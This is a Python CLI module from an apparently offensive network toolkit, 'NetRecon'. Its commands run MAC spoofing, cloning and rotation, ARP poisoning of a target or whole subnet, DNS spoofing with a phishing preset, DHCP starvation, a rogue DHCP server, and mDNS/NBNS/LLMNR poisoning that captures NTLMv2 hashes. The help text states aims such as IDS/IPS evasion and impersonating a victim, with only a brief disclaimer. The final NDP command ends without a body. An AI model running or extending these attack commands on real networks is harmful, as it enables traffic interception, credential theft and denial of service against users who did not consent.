"""
NetRecon — `spoof mac` CLI command
Full MAC identity manipulation with rich live UI and detailed help text.
"""

from __future__ import annotations

import time
from typing import Optional

import typer
from typing_extensions import Annotated
from rich.columns import Columns
from rich.panel import Panel
from rich.table import Table
from rich.live import Live
from rich.text import Text
from rich import box

from netrecon.utils.console import (
    console, make_table, print_error, print_info,
    print_section, print_success, print_warning, confirm_action,
)
from netrecon.utils.root_check import require_root

app = typer.Typer(
    name="spoof",
    help="🎭  MAC & identity spoofing — random, vendor, clone, cycle, restore",
    no_args_is_help=True,
)


# ─────────────────────────────────────────────────────────────────────────────
# Shared UI helpers
# ─────────────────────────────────────────────────────────────────────────────

def _render_mac_panel(spoofer, old_mac: str, new_mac: str, mode: str) -> Panel:
    """Build the confirmation panel shown after a successful MAC change."""
    from netrecon.modules.mac_spoofer import lookup_vendor

    t = Table(box=box.SIMPLE, show_header=False, padding=(0, 2))
    t.add_column("Field", style="bright_cyan", no_wrap=True)
    t.add_column("Value", style="bold white")

    old_vendor = lookup_vendor(old_mac)
    new_vendor = lookup_vendor(new_mac)

    t.add_row("Interface",    spoofer.interface)
    t.add_row("Mode",         f"[bold magenta]{mode}[/bold magenta]")
    t.add_row("Original MAC", f"{old_mac}  [dim]({old_vendor})[/dim]")
    t.add_row("New MAC",      f"[bold green]{new_mac}[/bold green]  [dim]({new_vendor})[/dim]")
    t.add_row("Auto-Restore", "[green]✔ Enabled[/green] (atexit + SIGTERM)")

    return Panel(
        t,
        title="[bold bright_cyan]🎭 MAC Spoofer — NetRecon v2.0[/bold bright_cyan]",
        border_style="bright_cyan",
        padding=(1, 2),
    )


def _render_info_panel(info: dict) -> Panel:
    """Build the status panel for --info."""
    from netrecon.modules.mac_spoofer import lookup_vendor

    t = Table(box=box.SIMPLE, show_header=False, padding=(0, 2))
    t.add_column("Field", style="bright_cyan", no_wrap=True)
    t.add_column("Value", style="white")

    cur = info["current_mac"]
    cur_vendor = lookup_vendor(cur) if cur != "N/A" else "Unknown"

    t.add_row("Interface",     info["interface"])
    t.add_row("Current MAC",   f"[bold]{cur}[/bold]  [dim]({cur_vendor})[/dim]")
    t.add_row("Original MAC",  info["original_mac"])
    t.add_row("Permanent MAC", info["permanent_mac"])
    t.add_row("Cycling",       "[green]Active[/green]" if info["cycling"] else "[dim]Off[/dim]")
    if info["cycling"]:
        t.add_row("Cycle Interval", f"{info['cycle_interval']}s")

    return Panel(
        t,
        title="[bold bright_cyan]📋 Interface Identity — NetRecon v2.0[/bold bright_cyan]",
        border_style="bright_cyan",
        padding=(1, 2),
    )


# ─────────────────────────────────────────────────────────────────────────────
# `netrecon spoof mac`
# ─────────────────────────────────────────────────────────────────────────────

@app.command("mac")
def mac_spoof(
    interface: Annotated[str, typer.Option("-i", "--interface",
        help="Network interface to spoof (e.g. wlan0, eth0)")] = "wlan0",

    random: Annotated[bool, typer.Option("--random", "-r",
        help=(
            "Generate a fully random MAC address.\n\n"
            "Example: netrecon --cli spoof mac -i wlan0 --random\n"
            "Sets the LA (locally-administered) bit so the address is clearly\n"
            "not a real hardware OUI — good practice in lab environments."
        ))] = False,

    vendor: Annotated[Optional[str], typer.Option("--vendor", "-V",
        help=(
            "Spoof with a real vendor OUI prefix.\n\n"
            "Example: netrecon --cli spoof mac -i wlan0 --vendor Apple\n"
            "Makes your card appear as an Apple device on the network.\n"
            "Useful before Evil Twin or ARP spoof to blend in with legit devices.\n"
            "Use --list-vendors to see available options."
        ))] = None,

    address: Annotated[Optional[str], typer.Option("--address", "-a",
        help=(
            "Set an exact MAC address.\n\n"
            "Example: netrecon --cli spoof mac -i wlan0 --address DE:AD:BE:EF:CA:FE\n"
            "Format: XX:XX:XX:XX:XX:XX (colon-separated hex pairs).\n"
            "Useful when you need to impersonate a specific known device."
        ))] = None,

    clone: Annotated[Optional[str], typer.Option("--clone", "-c",
        help=(
            "Clone the MAC address of a discovered host via ARP.\n\n"
            "Example: netrecon --cli spoof mac -i eth0 --clone 192.168.1.5\n"
            "Resolves the target IP to its MAC using the kernel ARP table or a\n"
            "live Scapy ARP probe, then applies that MAC to your interface.\n"
            "⚠ Both you and the target will share the same MAC — use carefully."
        ))] = None,

    restore: Annotated[bool, typer.Option("--restore",
        help=(
            "Restore the original hardware MAC address.\n\n"
            "Example: netrecon --cli spoof mac -i wlan0 --restore\n"
            "Tries in order: saved session record → ethtool permanent address.\n"
            "Always run this after a pentest session to clean up."
        ))] = False,

    info: Annotated[bool, typer.Option("--info",
        help=(
            "Show current vs original MAC with vendor lookup.\n\n"
            "Example: netrecon --cli spoof mac -i wlan0 --info\n"
            "No changes are made — read-only status display."
        ))] = False,

    cycle: Annotated[bool, typer.Option("--cycle",
        help=(
            "Continuously rotate the MAC every --interval seconds.\n\n"
            "Example: netrecon --cli spoof mac -i wlan0 --cycle --interval 30\n"
            "Useful for IDS/IPS evasion: each time window shows a different MAC.\n"
            "Pair with --vendor to cycle within one vendor's OUI space.\n"
            "Press Ctrl+C to stop and auto-restore the original MAC."
        ))] = False,

    interval: Annotated[int, typer.Option("--interval",
        help="Seconds between MAC rotations (used with --cycle, minimum 5)."
    )] = 30,

    list_vendors: Annotated[bool, typer.Option("--list-vendors",
        help=(
            "Print all vendor names available for --vendor.\n\n"
            "Example: netrecon --cli spoof mac --list-vendors\n"
            "Shows all entries in the OUI database bundled with NetRecon."
        ))] = False,

    persist: Annotated[bool, typer.Option("--persist",
        help=(
            "Write a udev rule so the spoofed MAC survives reboots.\n\n"
            "Example: netrecon --cli spoof mac -i wlan0 --vendor Apple --persist\n"
            "Writes to /etc/udev/rules.d/72-mac-spoof-<iface>.rules\n"
            "⚠ Requires root. Remove with --unpersist."
        ))] = False,

    unpersist: Annotated[bool, typer.Option("--unpersist",
        help="Remove the persistent udev MAC rule for this interface."
    )] = False,
):
    """🎭 Spoof, clone, cycle, or restore a network interface MAC address.

    \b
    QUICK EXAMPLES
    ──────────────
      Random MAC (LA-bit set, safe for labs):
        sudo netrecon --cli spoof mac -i wlan0 --random

      Look like an Apple device:
        sudo netrecon --cli spoof mac -i wlan0 --vendor Apple

      Look like a Samsung phone:
        sudo netrecon --cli spoof mac -i wlan0 --vendor Samsung_Mobile

      Set an exact address:
        sudo netrecon --cli spoof mac -i wlan0 --address DE:AD:BE:EF:CA:FE

      Clone a victim on the LAN:
        sudo netrecon --cli spoof mac -i eth0 --clone 192.168.1.5

      Rotate every 60 seconds (evasion):
        sudo netrecon --cli spoof mac -i wlan0 --cycle --interval 60 --vendor Cisco

      Show current/original info:
        netrecon --cli spoof mac -i wlan0 --info

      Restore to hardware MAC:
        sudo netrecon --cli spoof mac -i wlan0 --restore

      Make Apple spoof survive reboot:
        sudo netrecon --cli spoof mac -i wlan0 --vendor Apple --persist

    \b
    ⚠  LEGAL: For authorized testing only. MAC spoofing on unauthorized
       networks may violate local laws and network policies.
    """
    from netrecon.modules.mac_spoofer import MACSpoofer, get_vendor_list

    # ── --list-vendors (no root needed) ──────────────────────────────────────
    if list_vendors:
        vendors = get_vendor_list()
        print_section("Available Vendors for --vendor")
        # Display in 3-column layout
        cols = [Text(v, style="bright_cyan") for v in vendors]
        console.print(Columns(cols, equal=True, expand=False))
        print_info(f"Total: {len(vendors)} vendors. Usage: --vendor \"Apple\"")
        return

    # ── --info (no root needed) ───────────────────────────────────────────────
    if info:
        spoofer = MACSpoofer(interface)
        console.print(_render_info_panel(spoofer.get_info()))
        return

    # ── All write operations require root ─────────────────────────────────────
    require_root()
    spoofer = MACSpoofer(interface)
    old_mac = spoofer.get_info()["current_mac"]

    # ── --restore ─────────────────────────────────────────────────────────────
    if restore:
        print_section("Restoring Original MAC")
        try:
            ok = spoofer.restore()
            if ok:
                new_info = spoofer.get_info()
                print_success(f"Restored: {new_info['current_mac']} ({new_info['vendor']})")
            else:
                print_error("Restore failed — MAC may not have changed.")
        except RuntimeError as e:
            print_error(str(e))
        return

    # ── --unpersist ───────────────────────────────────────────────────────────
    if unpersist:
        removed = spoofer.remove_udev_rule()
        if removed:
            print_success(f"Removed persistent udev rule for {interface}.")
        else:
            print_warning(f"No persistent udev rule found for {interface}.")
        return

    # ── Determine the spoof mode ──────────────────────────────────────────────
    new_mac: Optional[str] = None
    mode = ""

    if address:
        # Validate before proceeding
        from netrecon.modules.mac_spoofer import validate_mac
        if not validate_mac(address):
            print_error(f"Invalid MAC format: '{address}'. Use XX:XX:XX:XX:XX:XX")
            raise typer.Exit(1)
        if not confirm_action(f"Set MAC on {interface} to {address}?"):
            raise typer.Exit(0)
        new_mac = spoofer.spoof_address(address) and address.upper()
        mode = "Exact Address"

    elif clone:
        print_info(f"Resolving MAC for {clone} via ARP …")
        with console.status(f"[bright_cyan]Probing {clone}…[/bright_cyan]"):
            try:
                new_mac = spoofer.spoof_clone(clone)
                mode = f"Clone of {clone}"
            except RuntimeError as e:
                print_error(str(e))
                raise typer.Exit(1)

    elif vendor:
        try:
            new_mac = spoofer.spoof_vendor(vendor)
            mode = f"Vendor: {vendor}"
        except ValueError as e:
            print_error(str(e))
            raise typer.Exit(1)

    elif random:
        new_mac = spoofer.spoof_random()
        mode = "Random (LA-bit set)"

    elif cycle:
        # Cycling mode — runs until Ctrl+C
        _run_cycle_mode(spoofer, interval, vendor)
        return

    else:
        # No flag — show info
        console.print(_render_info_panel(spoofer.get_info()))
        console.print("[dim]  Tip: use --random, --vendor, --address, --clone, --restore, or --cycle[/dim]")
        return

    # ── Show result panel ─────────────────────────────────────────────────────
    if new_mac:
        console.print(_render_mac_panel(spoofer, old_mac, new_mac, mode))

        if persist:
            ok = spoofer.install_udev_rule(new_mac)
            if ok:
                print_success(f"Persistent udev rule written for {interface}.")
            else:
                print_warning("Could not write udev rule — check permissions.")
    else:
        print_error("MAC change could not be verified.")


# ─────────────────────────────────────────────────────────────────────────────
# Cycling mode helper (runs in foreground until Ctrl+C)
# ─────────────────────────────────────────────────────────────────────────────

def _run_cycle_mode(spoofer, interval: int, vendor: Optional[str]) -> None:
    """Run MAC cycling with a live Rich display until interrupted."""
    from netrecon.modules.mac_spoofer import lookup_vendor

    console.print(Panel(
        f"[bold]Interface:[/bold] {spoofer.interface}\n"
        f"[bold]Interval:[/bold]  {interval}s\n"
        f"[bold]Vendor:[/bold]    {vendor or 'Random'}\n\n"
        "[dim]Press Ctrl+C to stop and restore original MAC.[/dim]",
        title="[bold bright_cyan]🔄 MAC Cycling Mode[/bold bright_cyan]",
        border_style="bright_cyan",
    ))

    spoofer.start_cycling(interval=interval, vendor=vendor)
    cycle_count = 0
    start = time.time()

    history: list[tuple[str, str, str]] = []  # (time, mac, vendor)

    table = Table(
        title="[bold bright_cyan]MAC Rotation History[/bold bright_cyan]",
        box=box.ROUNDED,
        border_style="bright_cyan",
        show_header=True,
        header_style="bold white on grey23",
    )
    table.add_column("#",        style="dim", width=4)
    table.add_column("Time",     style="cyan", width=10)
    table.add_column("MAC",      style="bold bright_green", width=20)
    table.add_column("Vendor",   style="white", width=20)
    table.add_column("Elapsed",  style="dim", width=10)

    try:
        with Live(table, refresh_per_second=2, console=console) as live:
            prev_mac = spoofer.get_info()["current_mac"]
            while True:
                time.sleep(0.5)
                cur = spoofer.get_info()["current_mac"]
                if cur != prev_mac:
                    cycle_count += 1
                    elapsed = f"{time.time() - start:.0f}s"
                    ts = time.strftime("%H:%M:%S")
                    v = lookup_vendor(cur)
                    history.append((ts, cur, v))

                    # Rebuild table each cycle (Rich Live refreshes it)
                    new_table = Table(
                        title="[bold bright_cyan]MAC Rotation History[/bold bright_cyan]",
                        box=box.ROUNDED, border_style="bright_cyan",
                        show_header=True, header_style="bold white on grey23",
                    )
                    new_table.add_column("#",      style="dim",              width=4)
                    new_table.add_column("Time",   style="cyan",             width=10)
                    new_table.add_column("MAC",    style="bold bright_green",width=20)
                    new_table.add_column("Vendor", style="white",            width=20)
                    new_table.add_column("Elapsed",style="dim",              width=10)
                    for i, (t_, m, vn) in enumerate(history[-20:], 1):
                        new_table.add_row(str(i), t_, m, vn, elapsed)

                    live.update(new_table)
                    prev_mac = cur

    except KeyboardInterrupt:
        pass
    finally:
        spoofer.stop_cycling()
        console.print(f"\n[yellow]Cycling stopped. Rotated {cycle_count} times.[/yellow]")
        ok = spoofer.restore()
        if ok:
            info = spoofer.get_info()
            print_success(f"Original MAC restored: {info['current_mac']}")
        else:
            print_warning("Could not auto-restore MAC. Run: netrecon --cli spoof mac -i {spoofer.interface} --restore")


# ─────────────────────────────────────────────────────────────────────────────
# `netrecon spoof multi` — spoof multiple interfaces simultaneously
# ─────────────────────────────────────────────────────────────────────────────

@app.command("multi")
def multi_spoof(
    interfaces: Annotated[str, typer.Option("-i", "--interfaces",
        help=(
            "Comma-separated list of interfaces to spoof simultaneously.\n\n"
            "Example: netrecon --cli spoof multi -i wlan0,eth0 --vendor Apple\n"
            "Each interface is spoofed in a parallel thread."
        ))],
    vendor: Annotated[Optional[str], typer.Option("--vendor", "-V",
        help="Spoof all interfaces with this vendor OUI. Example: --vendor Samsung"
    )] = None,
    random: Annotated[bool, typer.Option("--random", "-r",
        help="Apply random MAC to each interface (different MAC per interface)."
    )] = False,
    restore: Annotated[bool, typer.Option("--restore",
        help="Restore original MAC on all listed interfaces."
    )] = False,
):
    """🌐 Spoof MAC addresses on multiple interfaces simultaneously.

    \\b
    EXAMPLES
      Random MAC on wlan0 and eth0:
        sudo netrecon --cli spoof multi -i wlan0,eth0 --random

      Vendor spoof on two interfaces:
        sudo netrecon --cli spoof multi -i wlan0,eth0 --vendor "Cisco"

      Restore all:
        sudo netrecon --cli spoof multi -i wlan0,eth0 --restore
    """
    require_root()
    from netrecon.modules.mac_spoofer import MACSpoofer, lookup_vendor
    import concurrent.futures

    ifaces = [i.strip() for i in interfaces.split(",") if i.strip()]
    if not ifaces:
        print_error("No interfaces specified. Example: -i wlan0,eth0")
        raise typer.Exit(1)

    print_section(f"Multi-Interface Spoof — {', '.join(ifaces)}")

    results: dict[str, dict] = {}
    errors:  dict[str, str]  = {}

    def _spoof_one(iface: str) -> tuple[str, dict | str]:
        try:
            sp = MACSpoofer(iface)
            old = sp.get_info()["current_mac"]
            if restore:
                sp.restore()
                new = sp.get_info()["current_mac"]
                return iface, {"old": old, "new": new, "mode": "restore"}
            elif vendor:
                new = sp.spoof_vendor(vendor)
                return iface, {"old": old, "new": new, "mode": f"vendor:{vendor}"}
            elif random:
                new = sp.spoof_random()
                return iface, {"old": old, "new": new, "mode": "random"}
            else:
                return iface, {"old": old, "new": old, "mode": "no-op"}
        except Exception as exc:
            return iface, str(exc)

    with concurrent.futures.ThreadPoolExecutor(max_workers=len(ifaces)) as pool:
        futures = {pool.submit(_spoof_one, iface): iface for iface in ifaces}
        for fut in concurrent.futures.as_completed(futures):
            iface, result = fut.result()
            if isinstance(result, str):
                errors[iface] = result
            else:
                results[iface] = result

    # Display results table
    t = make_table("Multi-Interface Results", [
        ("Interface", "key"),
        ("Mode", "muted"),
        ("Old MAC", "muted"),
        ("New MAC", "accent"),
        ("Vendor", "value"),
        ("Status", "value"),
    ])
    for iface in ifaces:
        if iface in results:
            r = results[iface]
            new_vendor = lookup_vendor(r["new"])
            status = "[green]✔ OK[/green]"
            t.add_row(iface, r["mode"], r["old"], r["new"], new_vendor, status)
        else:
            t.add_row(iface, "-", "-", "-", "-", f"[red]✗ {errors.get(iface, 'Error')}[/red]")
    console.print(t)


# ─────────────────────────────────────────────────────────────────────────────
# `netrecon spoof probe` — rotate MAC on each unique probe request seen
# ─────────────────────────────────────────────────────────────────────────────

@app.command("probe")
def probe_spoof(
    interface: Annotated[str, typer.Option("-i", "--interface",
        help="Managed-mode interface to spoof (e.g. wlan0)"
    )] = "wlan0",
    mon_interface: Annotated[str, typer.Option("-m", "--monitor",
        help="Monitor-mode interface to sniff probe requests on (e.g. wlan0mon)"
    )] = "wlan0mon",
    vendor: Annotated[Optional[str], typer.Option("--vendor",
        help="Cycle MACs within a specific vendor (optional). Example: --vendor Apple"
    )] = None,
    cooldown: Annotated[int, typer.Option("--cooldown",
        help="Minimum seconds between MAC changes (default 5)"
    )] = 5,
):
    """📡 Rotate MAC each time a new WiFi probe request is detected.

    Listens for 802.11 Probe Request frames on the monitor interface.
    Each time a unique SSID probe appears, rotates the MAC on the managed
    interface — useful for confusing wireless IDS/WIPS systems.

    \\b
    REQUIRES
      - wlan0mon in monitor mode (run: sudo airmon-ng start wlan0)
      - wlan0 in managed mode

    \\b
    EXAMPLES
      sudo netrecon --cli spoof probe -i wlan0 -m wlan0mon
      sudo netrecon --cli spoof probe -i wlan0 -m wlan0mon --vendor Samsung
    """
    require_root()
    from netrecon.modules.mac_spoofer import MACSpoofer, lookup_vendor
    from netrecon.listeners.wifi_listener import WiFiListener

    spoofer = MACSpoofer(interface)
    spoofer._ensure_original_saved()

    seen_ssids: set = set()
    last_change = 0.0
    rotation_count = 0

    def _on_probe(event) -> None:
        nonlocal last_change, rotation_count
        if event.kind != "probe":
            return
        ssid = event.ssid or ""
        now  = time.time()
        if ssid not in seen_ssids and (now - last_change) >= cooldown:
            seen_ssids.add(ssid)
            try:
                if vendor:
                    new_mac = spoofer.spoof_vendor(vendor)
                else:
                    new_mac = spoofer.spoof_random()
                rotation_count += 1
                last_change = now
                console.print(
                    f"  [dim]{time.strftime('%H:%M:%S')}[/dim]  "
                    f"Probe: [bright_green]{ssid!r}[/bright_green] → "
                    f"New MAC: [bold bright_cyan]{new_mac}[/bold bright_cyan]  "
                    f"[dim]({lookup_vendor(new_mac)})[/dim]"
                )
            except Exception as exc:
                console.print(f"  [red]MAC change failed: {exc}[/red]")

    listener = WiFiListener(interface=mon_interface, on_event=_on_probe)

    console.print(Panel(
        f"[bold]Managed iface:[/bold]  {interface}\n"
        f"[bold]Monitor iface:[/bold] {mon_interface}\n"
        f"[bold]Vendor filter:[/bold] {vendor or 'Random'}\n"
        f"[bold]Cooldown:[/bold]      {cooldown}s\n\n"
        "[dim]Watching probe requests… Press Ctrl+C to stop.[/dim]",
        title="[bold bright_cyan]📡 Probe Request Spoofer[/bold bright_cyan]",
        border_style="bright_cyan",
    ))

    listener.start()
    try:
        while listener.is_running():
            time.sleep(0.5)
    except KeyboardInterrupt:
        pass
    finally:
        listener.stop()
        console.print(f"\n[yellow]Stopped. MAC rotated {rotation_count} times.[/yellow]")
        spoofer.restore()
        print_success(f"Original MAC restored: {spoofer.get_info()['current_mac']}")


@app.command("arp")
def arp_spoof(
    target: Annotated[Optional[str], typer.Option("-t", "--target",
        help="Victim IP address. Use --all to poison every live host in --subnet.")] = None,
    gateway: Annotated[Optional[str], typer.Option("-g", "--gateway",
        help="Gateway/router IPv4 address to impersonate.")] = None,
    interface: Annotated[str, typer.Option("-i", "--interface",
        help="Network interface to use.")] = "eth0",
    all_hosts: Annotated[bool, typer.Option("--all",
        help="Enumerate --subnet and poison all resolvable hosts except gateway.")] = False,
    subnet: Annotated[Optional[str], typer.Option("--subnet",
        help="Subnet CIDR for --all, e.g. 192.168.1.0/24.")] = None,
    interval: Annotated[float, typer.Option("--interval",
        help="Seconds between poison rounds.")] = 2.0,
    gratuitous: Annotated[bool, typer.Option("--gratuitous",
        help="Also send gratuitous ARP announcements during poisoning.")] = False,
    max_arp_pps: Annotated[int, typer.Option("--max-arp-pps",
        help="Auto-throttle when ARP send rate exceeds this threshold.")] = 50,
    watch: Annotated[bool, typer.Option("--watch",
        help="Run ARP watch alongside poisoning to detect MAC changes/storms.")] = False,
):
    """Poison ARP caches for authorized MITM lab testing."""
    require_root()
    from netrecon.modules.arp_spoofer import ARPSpoofer, ARPWatcher

    if not gateway:
        print_error("--gateway is required")
        raise typer.Exit(1)

    watcher = None
    if watch:
        watcher = ARPWatcher(
            interface=interface,
            on_change=lambda e: print_warning(
                f"ARP change: {e['ip']} {e['old_mac']} -> {e['new_mac']}"
            ),
            on_storm=lambda rate: print_warning(f"ARP storm detected: {rate} pps"),
        )
        watcher.start()

    spoofer = ARPSpoofer(
        interface=interface,
        interval=interval,
        max_arp_pps=max_arp_pps,
        gratuitous=gratuitous,
    )
    try:
        if all_hosts:
            if not subnet:
                print_error("--subnet is required with --all")
                raise typer.Exit(1)
            targets = spoofer.add_subnet(gateway, subnet)
            print_success(f"Resolved {len(targets)} host(s) in {subnet}; poisoning bidirectionally.")
        else:
            if not target:
                print_error("Provide --target or use --all --subnet")
                raise typer.Exit(1)
            spoofer.add_target(target, gateway)
            print_success(f"Target registered: {target} <-> {gateway}")

        spoofer.start()
        print_info("ARP spoofing active. Press Ctrl+C to stop and restore ARP tables.")
        while spoofer.is_running():
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        spoofer.stop()
        if watcher:
            watcher.stop()
        print_success(f"Stopped. Sent {spoofer.packets_sent} ARP packet(s).")


@app.command("dns")
def dns_spoof(
    target: Annotated[Optional[str], typer.Option("-t", "--target",
        help="Optional victim IP label for display only. Filtering is done by MITM/sniff position.")] = None,
    interface: Annotated[str, typer.Option("-i", "--interface",
        help="Network interface to sniff DNS on.")] = "eth0",
    domain: Annotated[Optional[str], typer.Option("--domain",
        help="Domain to spoof. Supports wildcards like *.example.com.")] = None,
    ip: Annotated[Optional[str], typer.Option("--ip",
        help="Redirect IP for --domain or redirect-all/phishing portal.")] = None,
    preset: Annotated[Optional[str], typer.Option("--preset",
        help="Preset: phishing, sinkhole, redirect-all.")] = None,
    rules_file: Annotated[Optional[str], typer.Option("--rules-file",
        help="JSON/YAML DNS rules file.")] = None,
    upstream_dns: Annotated[str, typer.Option("--upstream-dns",
        help="Real DNS server for transparent forwarding.")] = "8.8.8.8",
    ttl: Annotated[int, typer.Option("--ttl", help="TTL for spoofed records.")] = 300,
    spoof_mx: Annotated[bool, typer.Option("--spoof-mx",
        help="Also inject MX answers when applicable.")] = False,
    spoof_ns: Annotated[bool, typer.Option("--spoof-ns",
        help="Also inject NS answers when applicable.")] = False,
):
    """Inject spoofed DNS answers and relay non-matching queries upstream."""
    require_root()
    from netrecon.modules.dns_spoofer import (
        DNSSpoofer, build_phishing_preset, build_redirect_all_preset,
        build_sinkhole_preset, load_rules_file,
    )

    spoof_map: dict[str, str] = {}
    if rules_file:
        spoof_map, upstream_dns = load_rules_file(rules_file)
    if preset == "phishing":
        portal_ip = ip or "192.168.1.100"
        spoof_map.update(build_phishing_preset(portal_ip))
    elif preset == "sinkhole":
        spoof_map.update(build_sinkhole_preset())
    elif preset == "redirect-all":
        portal_ip = ip or "192.168.1.100"
        spoof_map.update(build_redirect_all_preset(portal_ip))
    elif preset:
        print_error("Unknown preset. Use phishing, sinkhole, or redirect-all.")
        raise typer.Exit(1)
    if domain:
        if not ip:
            print_error("--ip is required with --domain")
            raise typer.Exit(1)
        spoof_map[domain] = ip
    if not spoof_map:
        print_error("No DNS rules provided. Use --domain/--ip, --preset, or --rules-file.")
        raise typer.Exit(1)

    def _on_spoof(entry: dict) -> None:
        console.print(
            f"  [dim]{entry['timestamp']}[/dim] SPOOFED "
            f"{entry['src_ip']} queried [bright_cyan]{entry['domain']}[/bright_cyan] "
            f"-> [bold bright_green]{entry['spoofed_ip']}[/bold bright_green]"
        )

    spoofer = DNSSpoofer(
        interface=interface,
        spoof_map=spoof_map,
        upstream_dns=upstream_dns,
        ttl=ttl,
        on_spoof=_on_spoof,
        spoof_mx=spoof_mx,
        spoof_ns=spoof_ns,
    )
    console.print(Panel(
        f"[bold]Target:[/bold] {target or 'any observed DNS client'}\n"
        f"[bold]Interface:[/bold] {interface}\n"
        f"[bold]Rules:[/bold] {len(spoof_map)}\n"
        f"[bold]Upstream:[/bold] {upstream_dns}\n\n"
        "[dim]Press Ctrl+C to stop.[/dim]",
        title="[bold bright_cyan]DNS Spoofer Active[/bold bright_cyan]",
        border_style="bright_cyan",
    ))
    try:
        spoofer.start()
        while spoofer.is_running():
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        spoofer.stop()
        stats = spoofer.stats()
        print_success(
            f"Stopped. Queries={stats['total_queries']} spoofed={stats['total_spoofed']} "
            f"forwarded={stats['total_forwarded']}"
        )


@app.command("dhcp")
def dhcp_spoof(
    interface: Annotated[str, typer.Option("-i", "--interface",
        help="Network interface to use.")] = "eth0",
    starve: Annotated[bool, typer.Option("--starve",
        help="Run DHCP starvation using randomized MAC addresses.")] = False,
    rogue: Annotated[bool, typer.Option("--rogue",
        help="Start a rogue DHCP server.")] = False,
    count: Annotated[int, typer.Option("--count",
        help="Number of starvation DISCOVER packets.")] = 500,
    rate: Annotated[int, typer.Option("--rate",
        help="Starvation packets per second.")] = 50,
    server_ip: Annotated[Optional[str], typer.Option("--server-ip",
        help="Alias for --gateway when starting rogue DHCP.")] = None,
    lease_range: Annotated[Optional[str], typer.Option("--lease-range",
        help="Lease range as START-END, e.g. 192.168.50.10-192.168.50.200.")] = None,
    gateway: Annotated[str, typer.Option("--gateway",
        help="Gateway/router option to hand to clients.")] = "192.168.50.1",
    dns: Annotated[Optional[str], typer.Option("--dns",
        help="DNS server option to hand to clients. Defaults to gateway.")] = None,
    lease_time: Annotated[int, typer.Option("--lease-time",
        help="Lease time in minutes for rogue DHCP.")] = 2,
):
    """Run DHCP starvation and/or a rogue DHCP server."""
    require_root()
    from netrecon.modules.dhcp_starver import DHCPRogueServer, DHCPStarver

    if not starve and not rogue:
        print_error("Choose --starve, --rogue, or both.")
        raise typer.Exit(1)

    if starve:
        starver = DHCPStarver(interface=interface, count=count, rate=rate)
        print_info(f"Starting DHCP starvation: {count} packets at {rate} pps.")
        starver.start_starvation()
        starver.wait()
        print_success(f"Starvation burst complete. Sent {starver.packets_sent} packet(s).")

    if rogue:
        lease_start, lease_end = "192.168.50.10", "192.168.50.200"
        if lease_range:
            if "-" not in lease_range:
                print_error("--lease-range must be START-END")
                raise typer.Exit(1)
            lease_start, lease_end = [part.strip() for part in lease_range.split("-", 1)]
        effective_gateway = server_ip or gateway
        server = DHCPRogueServer(
            interface=interface,
            gateway=effective_gateway,
            dns=dns or effective_gateway,
            lease_start=lease_start,
            lease_end=lease_end,
            lease_time=lease_time,
            on_client=lambda c: print_success(
                f"DHCP lease: {c['ip']} -> {c['mac']} ({c.get('hostname', '?')})"
            ),
        )
        try:
            server.start()
            print_info("Rogue DHCP server active. Press Ctrl+C to stop.")
            while server.is_running() or server._proc is None:
                time.sleep(1)
        except KeyboardInterrupt:
            pass
        finally:
            server.stop()
            print_success(f"Rogue DHCP stopped. Clients observed: {len(server.clients)}")


@app.command("mdns")
def mdns_spoof(
    attacker_ip: Annotated[str, typer.Option("--ip",
        help="Attacker IP to advertise in mDNS/NBNS/LLMNR responses.")],
    interface: Annotated[str, typer.Option("-i", "--interface",
        help="Network interface to use.")] = "eth0",
    respond_all: Annotated[bool, typer.Option("--respond-all",
        help="Responder mode: answer all observed local/broadcast names.")] = False,
    session_dir: Annotated[str, typer.Option("--session-dir",
        help="Directory for discovered_names.txt and hashes.")] = "output/sessions/spoof",
):
    """Run mDNS and NBNS poisoning, with optional full responder mode."""
    require_root()
    from netrecon.modules.mdns_poisoner import MDNSPoisoner, NBNSPoisoner, ResponderEngine

    def _on_query(entry: dict) -> None:
        console.print(
            f"  [dim]{entry['timestamp']}[/dim] {entry['protocol']} "
            f"[bright_cyan]{entry['name']}[/bright_cyan] from {entry['from_ip']}"
        )

    engine = (
        ResponderEngine(attacker_ip, interface, session_dir=session_dir, on_query=_on_query)
        if respond_all else None
    )
    poisoners = []
    if engine is None:
        poisoners = [
            MDNSPoisoner(attacker_ip, interface=interface, respond_all=True,
                         on_query=_on_query, session_dir=session_dir),
            NBNSPoisoner(attacker_ip, interface=interface,
                         on_query=_on_query, session_dir=session_dir),
        ]
    try:
        if engine:
            engine.start()
        else:
            for p in poisoners:
                p.start()
        print_info("mDNS/NBNS poisoner active. Press Ctrl+C to stop.")
        while engine.is_running() if engine else any(p.is_running() for p in poisoners):
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        if engine:
            engine.stop()
            count = engine.query_count()
        else:
            for p in poisoners:
                p.stop()
            count = sum(p.query_count for p in poisoners)
        print_success(f"Stopped. Queries observed: {count}")


@app.command("llmnr")
def llmnr_spoof(
    attacker_ip: Annotated[str, typer.Option("--ip",
        help="Attacker IP to advertise in LLMNR responses.")],
    interface: Annotated[str, typer.Option("-i", "--interface",
        help="Network interface to use.")] = "eth0",
    session_dir: Annotated[str, typer.Option("--session-dir",
        help="Directory for ntlmv2_hashes.txt.")] = "output/sessions/spoof",
):
    """Run LLMNR poisoning and persist captured NTLMv2 hashes."""
    require_root()
    from netrecon.modules.mdns_poisoner import LLMNRPoisoner

    poisoner = LLMNRPoisoner(
        attacker_ip=attacker_ip,
        interface=interface,
        session_dir=session_dir,
        on_query=lambda e: console.print(
            f"  [dim]{e['timestamp']}[/dim] LLMNR "
            f"[bright_cyan]{e['name']}[/bright_cyan] from {e['from_ip']}"
        ),
        on_hash=lambda h: print_success(f"Captured NTLMv2 hash for {h['domain']}\\{h['username']}"),
    )
    try:
        poisoner.start()
        print_info("LLMNR poisoner active. Press Ctrl+C to stop.")
        while poisoner.is_running():
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        poisoner.stop()
        print_success(
            f"Stopped. Queries={len(poisoner.get_queries())} hashes={len(poisoner.get_hashes())}"
        )


@app.command("ndp")
def ndp_spoof(
    target: Annotated[str, typer.Option("-t", "--target",
        help="Victim IPv6 address.")],
    gateway: Annotated[str, typer.Option("-g", "--gateway",
        help="Gateway IPv6 address.")],
    interface: Annotated[str, typer.Option("-i", "--interface",
        help="Network interface to use.")] = "eth0",
    interval: Annotated[float, typer.Option("--interval",
        help="Seconds between NDP poison rounds.")] = 3.0,
):
    """Poison IPv6 neighbor caches using spoofed NDP advertisements."""
